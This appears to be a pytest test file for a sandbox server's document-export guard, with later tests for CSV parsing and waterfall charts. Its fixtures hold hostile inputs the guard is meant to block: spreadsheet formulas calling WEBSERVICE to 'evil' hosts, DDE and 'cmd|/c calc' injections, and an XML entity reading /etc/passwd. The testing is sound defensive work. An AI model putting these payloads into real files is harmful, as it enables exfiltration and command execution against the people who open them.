        sandbox={"template": "python", "backend": "local"},
        session={"state": "ready"},
    )

    @contextlib.asynccontextmanager
    async def _use(*_a, **_kw):
        yield fake_held

    async def _noop_async(*_a, **_kw):
        return []

    async def _check(_tool):
        return SimpleNamespace(claims=claims, permitted=[])

    mcp_server._sessions.use = _use  # type: ignore[assignment]
    mcp_server._sessions.taint = _noop_async  # type: ignore[assignment]
    mcp_server._sessions.sync_reads = _noop_async  # type: ignore[assignment]
    tools = {n: mcp_server._tool_manager._tools[n].fn for n in ("export", "snapshot")}
    for fn in tools.values():
        for cell in fn.__closure__ or ():
            if cell.cell_contents.__class__.__name__ == "Guard":
                cell.cell_contents.check = _check

    async def _export(name: str, data: bytes) -> str | None:
        """Return the refusal message, or `None` when the export succeeded."""
        files[name] = data
        res = await tools["export"](path=name, name=None)
        return res.content[0].text if res.is_error else None

    async def _snapshot(members: dict[str, bytes]) -> str | None:
        files[".conclave/snapshot.tgz"] = gzip.compress(_tar(members))
        res = await tools["snapshot"]()
        return res.content[0].text if res.is_error else None

    def _zip(entries: dict[str, str | bytes], *, comment: bytes = b"") -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            for name, body in entries.items():
                zf.writestr(name, body)
            zf.comment = comment
        return buf.getvalue()

    def _tar(entries: dict[str, bytes], mode: str = "w") -> bytes:
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode=mode) as tf:
            for name, body in entries.items():
                ti = tarfile.TarInfo(name)
                ti.size = len(body)
                tf.addfile(ti, io.BytesIO(body))
        return buf.getvalue()

    ss_ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    content_types = '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>'
    manifest = '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>'
    odf_ns = " ".join(
        f'xmlns:{p}="urn:oasis:names:tc:opendocument:xmlns:{p}:1.0"' for p in ("office", "table", "text", "presentation")
    ) + ' xmlns:xlink="http://www.w3.org/1999/xlink"'

    def _xlsx(sheet: str | bytes) -> bytes:
        return _zip({"[Content_Types].xml": content_types, "xl/worksheets/sheet1.xml": sheet})

    def _odf(kind: str, body: str, *, manifest_xml: str = manifest) -> bytes:
        return _zip(
            {
                "mimetype": f"application/vnd.oasis.opendocument.{kind}",
                "META-INF/manifest.xml": manifest_xml,
                "content.xml": f"<office:document-content {odf_ns}><office:body><office:{kind}>{body}</office:{kind}>"
                "</office:body></office:document-content>",
            }
        )

    # ---- H-1: every audit gets its own thread, which has exited (freeing its xmlDict) before the result is used.
    ctx_var: contextvars.ContextVar[str] = contextvars.ContextVar("v12", default="unset")
    ctx_var.set("copied")
    workers: list[threading.Thread] = []

    def _probe(value: int, *, extra: int) -> tuple[int, str]:
        workers.append(threading.current_thread())
        return value + extra, ctx_var.get()

    for _ in range(3):
        assert await srv_mod._run_in_fresh_thread(_probe, 1, extra=2) == (3, "copied")
        assert not workers[-1].is_alive()
    assert len({id(t) for t in workers}) == 3
    assert all(t.daemon and t is not threading.main_thread() for t in workers)

    def _raise(exc: BaseException) -> None:
        raise exc

    with pytest.raises(ValueError, match="boom"):
        await srv_mod._run_in_fresh_thread(_raise, ValueError("boom"))
    with pytest.raises(RuntimeError):
        await srv_mod._run_in_fresh_thread(_raise, StopIteration())

    # A cancelled waiter returns at once; a shielded audit still resolves only when its worker is done.
    started, gate = threading.Event(), threading.Event()

    def _wait_for_gate() -> str:
        started.set()
        gate.wait(10)
        return "done"

    audit = asyncio.ensure_future(srv_mod._run_in_fresh_thread(_wait_for_gate))
    released: list[bool] = []
    audit.add_done_callback(lambda _f: released.append(True))
    outer = asyncio.ensure_future(asyncio.wait_for(asyncio.shield(audit), 0.05))
    with pytest.raises(TimeoutError):
        await outer
    assert started.is_set() and not released
    gate.set()
    assert await audit == "done"
    await asyncio.sleep(0)
    assert released

    async def _no_pool(*_a, **_kw):
        raise AssertionError("audits must not run on pooled threads")

    monkeypatch.setattr(srv_mod.asyncio, "to_thread", _no_pool)
    assert await _export("ok.xlsx", _xlsx(f'<worksheet xmlns="{ss_ns}"/>')) is None
    assert await _snapshot({"./a.csv": b"a,b\n1,2\n"}) is None

    many_pis = "".join(f"<?p{i}?>" for i in range(office._MAX_XML_PIS + 1))
    assert "processing instructions" in (await _export("pi.xlsx", _xlsx(f"<r>{many_pis}</r>")) or "")
    assert await _export("pi_ok.xlsx", _xlsx('<?mso-application progid="Excel.Sheet"?>' + "<?p?>" * 50 + "<r/>")) is None
    long_name = "t" * (office._MAX_XML_NAME_LEN + 1)
    for bad_xml in (f"<r><{long_name}/></r>", f'<r {long_name}="1"/>', f'<x:{long_name} xmlns:x="urn:x"/>'):
        assert "oversized XML name" in (await _export("name.xlsx", _xlsx(bad_xml)) or "")
        for part in ("[Content_Types].xml", "_rels/.rels"):
            pkg = {"[Content_Types].xml": content_types, "xl/workbook.xml": f'<workbook xmlns="{ss_ns}"/>', part: bad_xml}
            assert "oversized XML name" in (await _export("name.xlsx", _zip(pkg)) or ""), part
    assert await _export("name_ok.xlsx", _xlsx(f"<r><{'t' * office._MAX_XML_NAME_LEN}/></r>")) is None

    # ---- H-2: linear time, rejected cleanly, and a leading operator can never hide a call.
    def _cond(expr: str) -> bytes:
        return _odf("spreadsheet", f"<table:content-validation table:condition={quoteattr(expr)}/>")

    t0 = time.perf_counter()
    for bomb in ("a-" * 62_000, "is-true-formula(" * 7_800):
        assert office._audit_ods_condition(bomb, safe_names_lower=set()) == "oversized ODF condition"
    office._audit_ods_condition("a-" * 8_000, safe_names_lower=set())
    assert "unclosed call" in (office._audit_ods_condition("is-true-formula(" * 1_000, safe_names_lower=set()) or "")
    assert "unclosed" in (office._audit_ods_condition("[" * 16_000, safe_names_lower=set()) or "")
    calls = ("is-true-formula", "formula-is")
    assert office._extract_balanced_call_bodies("is-true-formula(" * 7_800, calls) is None
    nested = "is-true-formula(" * 7_800 + ")" * 7_800
    assert office._extract_balanced_call_bodies(nested, calls) == [nested[16:-1]]
    office._audit_ooow_formula("a-" * 8_000)
    office._audit_smil_anim_formula("a-" * 8_000)
    assert time.perf_counter() - t0 < 0.5
    assert office._extract_balanced_call_bodies('is-true-formula(A(")") ) and formula-is([.B1]=")")', calls) == [
        'A(")") ',
        '[.B1]=")"',
    ]
    for evil in (
        'cell-content()>1-WEBSERVICE("http://x/"&[.A1])',
        "cell-content()>1.-WEBSERVICE([.A1])",
        'is-true-formula(WEBSERVICE("http://x/"))',
        "is-true-formula(1) and is-true-formula(2",
    ):
        assert await _export("c.ods", _cond(evil)) is not None, evil
    assert "disallowed function" in (office._audit_ooow_formula("ooow:1-DDE(2)") or "")
    assert "disallowed function" in (office._audit_smil_anim_formula("1-DDE(2)") or "")
    for fine in (
        "of:is-true-formula(SUM([.A1:.B2])>MAX(3;4))",
        "of:cell-content-is-between(1,10)",
        'cell-content-is-in-list("a (b";"it\'s [x")',
        "cell-content()>-SUM([.A1:.A3])",
        "formula-is(['a\"b'.A1]=1)",
    ):
        assert await _export("c.ods", _cond(fine)) is None, fine

    # ---- M-1: ordinary PivotTable captions resolve; undeclared names, calls, and external references do not.
    def _pivot(fields: str, formula: str, *, item: str | None = None) -> bytes:
        calc = f"<calculatedItems><calculatedItem formula={quoteattr(item)}/></calculatedItems>" if item else ""
        return _zip(
            {
                "[Content_Types].xml": content_types,
                "xl/pivotCache/pivotCacheDefinition1.xml": f'<pivotCacheDefinition xmlns="{ss_ns}"><cacheFields>{fields}'
                f'<cacheField name="Calc" formula={quoteattr(formula)}/></cacheFields>{calc}</pivotCacheDefinition>',
            }
        )

    qty = '<cacheField name="Qty"/>'
    crowd = "".join(f'<s v="item {i}"/>' for i in range(office._MAX_DEFINED_NAMES + 1_000))
    years = '<cacheField name="Year"><sharedItems><n v="2024"/><n v="2023.0"/><d v="2024-01-31T00:00:00"/></sharedItems></cacheField>'
    for pivot in (
        _pivot(f'<cacheField name="C"><sharedItems>{crowd}</sharedItems></cacheField><cacheField name="Revenue"/>{qty}', "Revenue/Qty"),
        _pivot(f'<cacheField name="Revenue "/>{qty}', "'Revenue '/Qty+Revenue"),
        _pivot(f'<cacheField name="Rev [USD]"/><cacheField name="A|B"/>{qty}', "'Rev [USD]'/Qty+'A|B'"),
        _pivot(years + qty, "Qty*2", item="'2024'-'2023'+'2024-01-31T00:00:00'"),
    ):
        assert await _export("p.xlsx", pivot) is None
        with zipfile.ZipFile(io.BytesIO(pivot)) as zf:  # same verdict from the post-mutation verifier
            assert office._audit_xlsx_xml_formulas({n: zf.read(n) for n in zf.namelist()}) == []
    for pivot in (
        _pivot(qty, "'Rev [USD]'/Qty"),
        _pivot(f'<cacheField name="WEBSERVICE"/>{qty}', "'WEBSERVICE'(\"http://x\")"),
        _pivot(f'<cacheField name="[b.xlsx]S"/>{qty}', "'[b.xlsx]S'!A1*Qty"),
        _pivot('<cacheField name="cmd"/>', "cmd|'/c calc'!A0"),
        _pivot('<cacheField name="http://x"/>', "'http://x'"),
        _pivot('<cacheField name="\\\\h\\s"/>', "'\\\\h\\s'"),
    ):
        assert await _export("p.xlsx", pivot) is not None

    # ---- L-1: split credentials, alone and straddling a 256 KB chunk boundary.
    left, right = "AKIAIOSF", "ODNN7EXAMPLE"
    split = f'{left}<i title=">"></i>{right}'
    for markup in (
        f"<<b></b>a {split} >",
        f"<<!--x-->a {split} >",
        f"<?x >{split}",
        f"<?x >{split}<?y?>",
        f"<!-->{split}",
        f"<!-->{split}<!--x-->",
        f"<!--->{split}",
        f"<!--a--!>{split}",
        f'<!x " >{split}',
        f'</b " >{split}',
        f'<b a=x">{split}',
        f'<b =">{split}',
        f'<y " {split}',
        f'<!DOCTYPE html PUBLIC ">{split}',
        f'<y " {left}<i title="-->"></i>{right}',
        f'<!--x--><y " {left}<i title="--!>"></i>{right}',
        f'<!-->{left}<b title="x>y<a"></i>{right}',
        f'<b title="x>y<a">{split}',
        f"{left}</b a='>'>{right}",
        f"{left}<?p a>b?>{right}",
        f"{left}<!--> x -->{right}",
        f"{left}<![CDATA[>{right}",
        f"{left}<![CDATA[]]>{right}",
    ):
        assert "credential" in (await _export("x.html", markup.encode()) or ""), markup
        for cut in range(0, len(markup), 7):
            lead = b"<p>x</p>".ljust(srv_mod._SCAN_CHUNK_BYTES - cut)
            assert "credential" in (srv_mod._scan_export_normalized(lead + markup.encode() + b"<p>y</p>") or ""), (markup, cut)
    benign_html = '<!DOCTYPE html><html><!-- a --><p title=">">AKIA IOSF</p><b a=x">1 < 2</b><!--></html>'
    assert await _export("x.html", benign_html.encode()) is None
    # Tokens longer than the carry are compressed without changing state.
    for opener in ('<b a="', "<b a='", "<b ", "<b a", "<b a=", "<b a=x", "</b ", "<!--", "<?x", "<!x"):
        for filler in ("x", " ", "x "):
            long_token = opener + filler * 200_000
            for tail in (f'">{split}', f"'>{split}", f'=">">{split}', f"-->{split}", f'?>{left}<i a=">">{right}'):
                whole = long_token + tail
                got = srv_mod._IncrementalTextScanner("utf-8")
                pieces = [got._strip_html(whole[i : i + 65_536]) for i in range(0, len(whole), 65_536)]
                assert "".join(pieces) == srv_mod._IncrementalTextScanner("utf-8")._strip_html(whole)
                pieces = [got._strip_xml(whole[i : i + 65_536]) for i in range(0, len(whole), 65_536)]
                assert "".join(pieces) == srv_mod._IncrementalTextScanner("utf-8")._strip_xml(whole)
    for flood in (b"<a", b'<a"', b"<!--", b"<?", b'<b a="', b"<<b>", b'</b " >', b"<!---->", b"<b a= "):
        t0 = time.perf_counter()
        assert srv_mod._scan_export_normalized((flood * (9_000_000 // len(flood) + 1))[:9_000_000]) is None
        assert time.perf_counter() - t0 < 5.0, f"non-linear on {flood!r}"

    # ---- L-2: exactly one standard manifest DOCTYPE, only in an ODF package's manifest.
    doctype = '<!DOCTYPE manifest:manifest PUBLIC "-//OpenOffice.org//DTD Manifest 1.0//EN" "Manifest.dtd">'
    para = "<text:p>hi</text:p>"
    xml_decl = '<?xml version="1.0" encoding="UTF-8"?>\n'
    assert await _export("m.odt", _odf("text", para, manifest_xml=xml_decl + doctype + manifest)) is None
    for bad_dt in (
        doctype[:-1] + ' [<!ENTITY a "b">]>',
        doctype.replace('"Manifest.dtd"', '"http://evil/Manifest.dtd"'),
        doctype + doctype,
        doctype + '<!ENTITY a "b">',
        "<!DOCTYPE manifest:manifest>",
        '<!DOCTYPE manifest:manifest SYSTEM "file:///etc/passwd">',
    ):
        assert "DOCTYPE" in (await _export("m.odt", _odf("text", para, manifest_xml=bad_dt + manifest)) or ""), bad_dt
    in_content = {"META-INF/manifest.xml": manifest, "content.xml": f"{doctype}<office:document-content {odf_ns}/>"}
    assert "DOCTYPE" in (await _export("m.odt", _zip(in_content)) or "")
    in_ooxml = {"[Content_Types].xml": content_types, "xl/workbook.xml": f'{doctype}<workbook xmlns="{ss_ns}"/>'}
    assert "DOCTYPE" in (await _export("m.xlsx", _zip(in_ooxml)) or "")

    class _Dribble(io.BytesIO):
        """Return one byte per read so every declaration straddles reads."""

        def read(self, size: int | None = -1) -> bytes:
            return super().read(1 if size else 0)

    def _drain(raw: str, *, allow: bool) -> None:
        guard = office._SafeXmlGuardStream(_Dribble(raw.encode()), allow_odf_manifest_doctype=allow)
        while guard.read(65_536):
            pass

    _drain(xml_decl + doctype + manifest, allow=True)
    for raw, allow in ((doctype + manifest, False), (doctype + doctype, True), (doctype[:-1] + " [", True)):
        with pytest.raises(ValueError, match="DOCTYPE"):
            _drain(raw, allow=allow)

    # ---- L-3: the tail window covers a maximum comment plus NUL padding, even with a decoy signature in the comment.
    secret = {"k.txt": left + right}
    for comment in (b"c" * 62_000, b"PK\x05\x06" + b"c" * 62_000):
        hidden = b"MZ" + b"x" * 300 + _zip(secret, comment=comment) + b"\x00" * 10_240
        for name, data in (
            ("h.bin", hidden),
            ("h.zip", _zip({"a.bin": hidden})),
            ("h.tar", _tar({"a.bin": hidden})),
            ("h.tar.gz", _tar({"a.bin": hidden}, "w:gz")),
            ("h.gz", gzip.compress(hidden)),
            ("h.xlsx", _zip({"[Content_Types].xml": content_types, "xl/media/i.png": hidden})),
        ):
            assert await _export(name, data) is not None, name
        assert await _snapshot({"./a.bin": hidden}) is not None
        assert await _snapshot({"./a.zip": _zip({"a.bin": hidden})}) is not None
    padded = b"\x7fELF" + b"data" * 40_000 + b"\x00" * 10_240
    assert await _export("plain.bin", padded) is None
    assert await _snapshot({"./plain.bin": padded}) is None

    # ---- L-4: Writer string literals and Impress slide names.
    def _writer(formula: str) -> bytes:
        return _odf("text", f"<text:p><text:expression text:formula={quoteattr(formula)}/></text:p>")

    def _slide_link(href: str) -> bytes:
        attrs = f'presentation:action="show" xlink:href={quoteattr(href)}'
        return _odf("presentation", f"<presentation:event-listener {attrs}/>")

    for formula in ('ooow:"http://acme.com"', 'ooow:"a|b"', 'ooow:"#1 ""x"""'):
        assert await _export("w.odt", _writer(formula)) is None, formula
    for formula in ('ooow:WEBSERVICE("http://acme.com")', "ooow:http://acme.com", "ooow:cmd|x", 'ooow:"a', 'ooow:"a"|b'):
        assert await _export("w.odt", _writer(formula)) is not None, formula
    assert await _export("s.odp", _slide_link("#Q1..Q2")) is None
    for href in ("#http://x", "../a", "..", "#a\\b", "#file:x", "#javascript:x", "#vnd.sun.star.script:x"):
        assert await _export("s.odp", _slide_link(href)) is not None, href

    # ---- L-5: flat ODF behind long prologs, in every container and in UTF-8/UTF-16.
    evil_doc = (
        f'<office:document {odf_ns} office:mimetype="application/vnd.oasis.opendocument.spreadsheet"><office:body>'
        "<office:spreadsheet><table:table><table:table-row><table:table-cell "
        'table:formula="of:=WEBSERVICE(&quot;http://evil/&quot;)"/></table:table-row></table:table>'
        "</office:spreadsheet></office:body></office:document>"
    )
    good_doc = evil_doc.replace("WEBSERVICE(&quot;http://evil/&quot;)", "SUM([.A1:.A3])")
    prologs = ("<!--" + "x>" * 50_000 + "-->", "<?p " + "y" * 20_000 + "?>", " \n" * 10_000, "<?a?>\n<!--b-->" * 5_000)
    for prolog in prologs:
        for enc in ("utf-8", "utf-16"):
            for doc, blocked in ((evil_doc, True), (good_doc, False)):
                raw_doc = (prolog + doc).encode(enc)
                assert office.looks_like_flat_odf_bytes(raw_doc)
                assert office.stream_looks_like_flat_odf(raw_doc[:7], io.BytesIO(raw_doc[7:]))
                for name, data in (
                    ("f.xml", raw_doc),
                    ("f.zip", _zip({"a.xml": raw_doc})),
                    ("f.tar", _tar({"a.xml": raw_doc})),
                    ("f.tar.gz", _tar({"a.xml": raw_doc}, "w:gz")),
                    ("f.xml.gz", gzip.compress(raw_doc)),
                ):
                    assert (await _export(name, data) is not None) is blocked, (prolog[:8], enc, name)
    assert await _export("f.xml", evil_doc.replace("urn:oasis", "urn:oasi&#0115;").encode()) is not None
    entity_ns = evil_doc.replace("urn:oasis:names:tc:open", "&u;").replace("application/vnd.oasis.open", "x")
    assert await _export("f.xml", f'<!DOCTYPE a [<!ENTITY u "urn:oasis:">]>{entity_ns}'.encode()) is not None

    t0 = time.perf_counter()
    for other in (
        b"",
        b"<",
        b"plain text urn:oasis:names:tc:opendocument",
        b"\x89PNG\r\n" + b"\x00" * 9_000_000,
        b"<?xml version='1.0'?><!-- c --><root>" + b"<a/>" * 2_000_000 + b"</root>",
        b"<!DOCTYPE html><html><body>urn:oasis:names:tc:opendocument</body></html>",
        b"<!---->" * 1_000_000,
        b"<!--" + b"x" * 9_000_000,
        b"<document/>",
    ):
        assert not office.looks_like_flat_odf_bytes(other)
    assert time.perf_counter() - t0 < 2.0
    assert await _export("n.xml.gz", gzip.compress(prologs[0].encode() + b"<root/>")) is None


def test_v13_audit_ods_condition_named_range_deferred() -> None:
    """Opus 5.6 v13 M-1: ODS conditions (`table:content-validation`, `calcext:condition`, `style:map`) referencing
    post-table `<table:named-range>` definitions MUST export cleanly, while undeclared names and unsafe functions
    remain blocked!"""
    import io
    import zipfile

    from sandbox_mcp import office

    def _make_ods(
        *,
        validation_cond: str = "",
        cf_val: str = "",
        map_cond: str = "",
        named_ranges_xml: str = '<table:named-expressions><table:named-range table:name="TaxRate" table:base-cell-address="$Sheet1.$A$1" table:cell-range-address="$Sheet1.$B$1"/></table:named-expressions>',
    ) -> bytes:
        ns = (
            'xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
            'xmlns:style="urn:oasis:names:tc:opendocument:xmlns:style:1.0" '
            'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0"'
        )
        styles_blk = (
            f'<office:automatic-styles><style:style style:name="ce1" style:family="table-cell">'
            f'<style:map style:condition="{map_cond}" style:apply-style-name="Default"/>'
            f"</style:style></office:automatic-styles>"
            if map_cond
            else ""
        )
        val_blk = (
            f'<table:content-validations><table:content-validation table:name="v1" table:condition="{validation_cond}"/></table:content-validations>'
            if validation_cond
            else ""
        )
        cf_blk = (
            f'<calcext:conditional-formats><calcext:conditional-format calcext:target-range-address="Sheet1.A1:A10">'
            f'<calcext:condition calcext:value="{cf_val}" calcext:apply-style-name="Default"/>'
            f"</calcext:conditional-format></calcext:conditional-formats>"
            if cf_val
            else ""
        )
        content = (
            f'<?xml version="1.0" encoding="UTF-8"?>'
            f"<office:document-content {ns}>"
            f"{styles_blk}"
            f"<office:body><office:spreadsheet>"
            f"{val_blk}"
            f'<table:table table:name="Sheet1">'
            f"<table:table-row><table:table-cell/></table:table-row>"
            f"{cf_blk}"
            f"</table:table>"
            f"{named_ranges_xml}"
            f"</office:spreadsheet></office:body></office:document-content>"
        ).encode()
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("mimetype", b"application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr("content.xml", content)
        return buf.getvalue()

    # Valid named range declared AFTER tables in all three ODF condition slots -> MUST ALLOW!
    assert office.audit_ooxml_zip_stream(_make_ods(validation_cond="of:is-true-formula([.A1]&gt;TaxRate)"), expect_ooxml=True) is None
    assert office.audit_ooxml_zip_stream(_make_ods(cf_val="formula-is([.A1]&gt;TaxRate)"), expect_ooxml=True) is None
    assert office.audit_ooxml_zip_stream(_make_ods(map_cond="formula-is([.A1]&gt;TaxRate)"), expect_ooxml=True) is None
    # Undeclared name -> MUST BLOCK!
    assert office.audit_ooxml_zip_stream(_make_ods(validation_cond="of:is-true-formula([.A1]&gt;NoSuchName)"), expect_ooxml=True) is not None
    assert office.audit_ooxml_zip_stream(_make_ods(cf_val="formula-is([.A1]&gt;NoSuchName)"), expect_ooxml=True) is not None
    # Unsafe function inside condition -> MUST BLOCK!
    assert office.audit_ooxml_zip_stream(
        _make_ods(validation_cond='of:is-true-formula(WEBSERVICE("http://evil.example")&gt;TaxRate)'),
        expect_ooxml=True,
    ) is not None
    assert office.audit_ooxml_zip_stream(
        _make_ods(
            validation_cond="of:is-true-formula([.A1]&gt;BadExpr)",
            named_ranges_xml='<table:named-expressions><table:named-expression table:name="BadExpr" table:expression="of:=WEBSERVICE(&quot;http://evil.example&quot;)"/></table:named-expressions>',
        ),
        expect_ooxml=True,
    ) is not None


def test_load_table_splits_a_csv_saved_with_semicolons_at_its_semicolons(tmp_path, capsys):
    # What Excel saves where the decimal mark is a comma.
    eu = tmp_path / "eu.csv"
    eu.write_bytes(b'\xef\xbb\xbfName;Amount;Rate;Units;Due\r\nAcme;1.250,50;4,5;1.250;31.12.2025\r\n"Beta; Co";300;5;2.000;01.02.2026\r\n')
    df = ch.load_table(str(eu))
    assert list(df.columns) == ["Name", "Amount", "Rate", "Units", "Due"]
    assert df["Name"].tolist() == ["Acme", "Beta; Co"]
    assert df["Amount"].tolist() == ["1.250,50", "300"]
    assert df["Rate"].tolist() == [4.5, 5.0]
    assert df["Units"].tolist() == ["1.250", "2.000"]  # never 1.25: here the dot marks thousands
    assert df["Due"].tolist() == ["31.12.2025", "01.02.2026"]
    ch.inspect_files(str(eu))
    assert "2x5" in capsys.readouterr().out
    assert ch.load_table(str(eu), sep=";", thousands=".", decimal=",")["Amount"].tolist() == [1250.5, 300]

    # Semicolons with a dot as the decimal mark.
    dots = tmp_path / "dots.csv"
    dots.write_text("Name;Rate;Amount\nAcme;4.5;1,250\nBeta;5.25;2,000\n", encoding="utf-8")
    df = ch.load_table(str(dots))
    assert df["Rate"].tolist() == [4.5, 5.25] and df["Amount"].tolist() == ["1,250", "2,000"]


@pytest.mark.parametrize(
    ("text", "columns", "first"),
    [
        ("Name,Notes\nAcme,senior; secured\nBeta,none\n", ["Name", "Notes"], ["Acme", "senior; secured"]),
        ('Name,"Notes; other"\nAcme,"a; b"\nBeta,"c; d"\n', ["Name", "Notes; other"], ["Acme", "a; b"]),
        ("A;B,Rate\nUS;CA,1.5\n", ["A;B", "Rate"], ["US;CA", 1.5]),  # either could be the separator
        ("Notes\nsenior; secured\nnone\n", ["Notes"], ["senior; secured"]),
        ("a;b\tc\nd;e\tf\n", ["a;b\tc"], ["d;e\tf"]),
    ],
)
def test_load_table_reads_other_csvs_at_their_commas(tmp_path, text, columns, first):
    path = tmp_path / "plain.csv"
    path.write_text(text, encoding="utf-8")
    df = ch.load_table(str(path))
    assert list(df.columns) == columns and df.iloc[0].tolist() == first


def _drawn_bars(monkeypatch: pytest.MonkeyPatch, draw) -> list[tuple[float, float]]:
    """Where each bar that ``draw`` makes starts, and how tall it is."""
    from matplotlib.axes import Axes

    bars: list[tuple[float, float]] = []
    real = Axes.bar

    def spy(self, *args, **kwargs):
        made = real(self, *args, **kwargs)
        bars.extend((round(float(b.get_y()), 6), round(float(b.get_height()), 6)) for b in made)
        return made

    monkeypatch.setattr(Axes, "bar", spy)
    draw()
    return bars


WATERFALLS = [
    # Changes alone get no closing total.
    (["FY23 EBITDA", "Price", "Volume", "FX"], [100, 12, 5, -8], [(0, 100), (100, 12), (112, 5), (109, 8)]),
    (["Price", "Volume", "Net new debt"], [12, 5, 3], [(0, 12), (12, 5), (17, 3)]),
    (["Price", "Volume", "Mix"], [5, 3, 8], [(0, 5), (5, 3), (8, 8)]),
    # A closing figure is told by the sum of the others, also when rounded, or by its name.
    (["Opening", "Debt", "Growth", "Closing"], [3.5, 0.9, -0.3, 4.1], [(0, 3.5), (3.5, 0.9), (4.1, 0.3), (0, 4.1)]),
    (["FY23", "Price", "FX", "FY24"], [100.2, 12.3, -3.1, 109.5], [(0, 100.2), (100.2, 12.3), (109.4, 3.1), (0, 109.5)]),
    (["Start", "Other", "Total"], [10, 5, 18], [(0, 10), (10, 5), (0, 18)]),
    # So is a subtotal.
    (["Revenue", "Costs", "Gross profit", "Overheads"], [100, -60, 40, -25], [(0, 100), (40, 60), (0, 40), (15, 25)]),
]


@pytest.mark.parametrize(("labels", "values", "bars"), WATERFALLS)
def test_waterfalls_draw_only_real_totals_from_zero(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, labels: list[str], values: list[float], bars: list[tuple[float, float]]
) -> None:
    from sandbox_mcp.pptx_builder import _render_chart_png, resolve_theme

    chart = {"type": "waterfall", "labels": labels, "series": [{"name": "v", "values": values}]}
    theme = resolve_theme("institutional")
    with monkeypatch.context() as m:
        assert _drawn_bars(m, lambda: ch.save_waterfall(str(tmp_path / "w.png"), labels, values)) == bars
    with monkeypatch.context() as m:
        assert _drawn_bars(m, lambda: _render_chart_png(chart, 5_000_000, 3_000_000, theme)) == bars


def test_waterfall_totals_that_are_given_are_kept(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from sandbox_mcp.pptx_builder import _render_chart_png, resolve_theme

    labels, values, theme = ["Start", "Step", "Result"], [10, 5, 14], resolve_theme("institutional")
    rows = [{"stage": lbl, "val": v} for lbl, v in zip(labels, values, strict=True)]
    rows[-1]["isTotal"] = True
    for draw in (
        lambda: ch.save_waterfall(str(tmp_path / "w.png"), labels, values, totals=[0, -1]),
        lambda: _render_chart_png(
            {"type": "waterfall", "labels": labels, "values": values, "totals": [0, -1]}, 5_000_000, 3_000_000, theme
        ),
        lambda: _render_chart_png({"type": "waterfall", "xKey": "stage", "data": rows}, 5_000_000, 3_000_000, theme),
    ):
        with monkeypatch.context() as m:
            assert _drawn_bars(m, draw) == [(0, 10), (10, 5), (0, 14)]


def test_a_stacked_deck_chart_keeps_negative_parts_below_zero(monkeypatch: pytest.MonkeyPatch) -> None:
    from sandbox_mcp.pptx_builder import _render_chart_png, resolve_theme

    series = [{"name": n, "values": [v]} for n, v in (("Core", 100), ("NewCo", -30), ("Other", 20))]
    chart = {"type": "stacked_bar", "labels": ["2026"], "series": series}
    bars = _drawn_bars(monkeypatch, lambda: _render_chart_png(chart, 5_000_000, 3_000_000, resolve_theme("institutional")))
    assert bars == [(0, 100), (0, -30), (100, 20)]


@pytest.mark.parametrize(
    ("labels", "values", "totals"),
    [
        # A closing level may be off the sum: its parts were rounded one by one, or a small one was left out.
        (["FY23", "Price", "FX", "FY24"], [100, 12, -3, 110], {0, 3}),
        (["FY23 EBITDA", "Price", "Volume", "FX", "FY24 EBITDA"], [100, 12, 5, -8, 110], {0, 4}),
        (["FY23", "Price", "FX", "FY24"], [1000, 120, -30, 1095], {0, 3}),
        (["Start", "Price", "FX", "LTM"], [100, 12, -3, 110], {0, 3}),
        (["2024A", "Price", "FX", "2025E"], [100, 12, -3, 110], {0, 3}),
        (["Q4 23", "Price", "FX", "Q4 24"], [100, 12, -3, 110], {0, 3}),
        (["Dec-23", "Q1", "Q2", "Dec-24"], [100, 12, -3, 110], {0, 3}),
        (["Start", "Price", "FX", "EBIT"], [100, 12, -3, 110], {0, 3}),
        (["Start", "Inflows", "Fees", "NAV"], [100, 12, -3, 110], {0, 3}),
        (["Opening debt", "Drawn", "Repaid", "Debt"], [100, 12, -3, 110], {0, 3}),
        (["期初", "价格", "数量", "期末"], [100, 12, -3.5, 108.5], {0, 3}),
        # Changes stay changes.
        (["Price", "Volume", "Mix", "FX"], [12, 5, -3, -8], {0}),
        (["Price", "Volume", "Mix"], [5, 3, 8], {0}),
        (["FY23", "Price", "Volume", "FX"], [100, 12, -3, 110], {0}),
        (["Start", "Price", "FX", "EBITDA growth"], [100, 12, -3, 110], {0}),
        (["FY23", "Price", "FX", "FY24"], [100, 12, -3, 130], {0}),
        # A row of periods is a row of flows, also when one happens to equal those before it.
        (["Q1", "Q2", "Q3"], [10, 5, 15], {0}),
        (["2022", "2023", "2024E"], [125, 110, 235], {0}),
    ],
)
def test_a_waterfalls_closing_level_may_be_off_the_sum_by_rounding(
    labels: list[str], values: list[float], totals: set[int]
) -> None:
    assert ch.waterfall_totals(labels, values) == totals


def _chart_drawing(draw, monkeypatch: pytest.MonkeyPatch, method: str) -> list[list[float]]:
    """What was given to ``Axes.bar``, ``barh`` or ``plot`` as values, call by call."""
    from matplotlib.axes import Axes

    calls: list[list[float]] = []
    real = getattr(Axes, method)

    def spy(self, at, values, *args, **kwargs):
        calls.append(list(values))
        return real(self, at, values, *args, **kwargs)

    with monkeypatch.context() as m:
        m.setattr(Axes, method, spy)
        assert draw()
    return calls


@pytest.mark.parametrize(("kind", "method"), [("bar", "bar"), ("stacked_bar", "bar"), ("horizontal_bar", "barh")])
def test_a_deck_chart_leaves_out_missing_values(monkeypatch: pytest.MonkeyPatch, kind: str, method: str) -> None:
    from sandbox_mcp.pptx_builder import _render_chart_png, resolve_theme

    values = [4, None, 0, "n/a", "(1,200)", float("nan")]
    chart = {"type": kind, "labels": list("abcdef"), "series": [{"name": "v", "values": values}]}
    drawn = _chart_drawing(lambda: _render_chart_png(chart, 5_000_000, 3_000_000, resolve_theme("institutional")), monkeypatch, method)
    assert drawn == [[4, 0, -1200]]


